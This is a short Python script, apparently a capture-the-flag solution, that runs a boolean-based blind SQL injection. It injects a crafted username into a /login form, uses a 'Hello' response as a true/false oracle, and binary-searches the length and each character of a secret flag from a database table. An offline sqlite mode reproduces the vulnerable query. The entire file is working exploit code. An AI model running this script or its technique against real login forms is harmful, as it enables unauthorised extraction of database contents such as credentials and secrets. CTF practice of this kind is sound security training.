import sys, urllib.request, urllib.parse
base = sys.argv[1].rstrip("/")
LOCAL = len(sys.argv) > 2  # offline test: argv[2]=flag, uses sqlite directly

if LOCAL:
    import sqlite3
    c = sqlite3.connect(":memory:")
    c.execute("create table users(username text, password text)")
    c.execute("insert into users values('admin','x')")
    c.execute("create table secret(flag text)")
    c.execute("insert into secret values(?)", (sys.argv[2],))

def oracle(cond):
    u = "admin' AND (%s) -- " % cond
    if LOCAL:
        return c.execute("SELECT * FROM users WHERE username='%s' AND password='';" % u).fetchone() is not None
    data = urllib.parse.urlencode({"username": u, "password": ""}).encode()
    return urllib.request.urlopen(base + "/login", data).read().decode().startswith("Hello")

def q(expr): return "(SELECT %s FROM secret LIMIT 1)" % expr

n = 0
lo, hi = 0, 200
while lo < hi:
    m = (lo + hi) // 2
    if oracle("%s>%d" % (q("length(flag)"), m)): lo = m + 1
    else: hi = m
n = lo
out = ""
for i in range(1, n + 1):
    lo, hi = 0, 128
    while lo < hi:
        m = (lo + hi) // 2
        if oracle("%s>%d" % (q("unicode(substr(flag,%d,1))" % i), m)): lo = m + 1
        else: hi = m
    out += chr(lo)
print(out, file=sys.stderr)
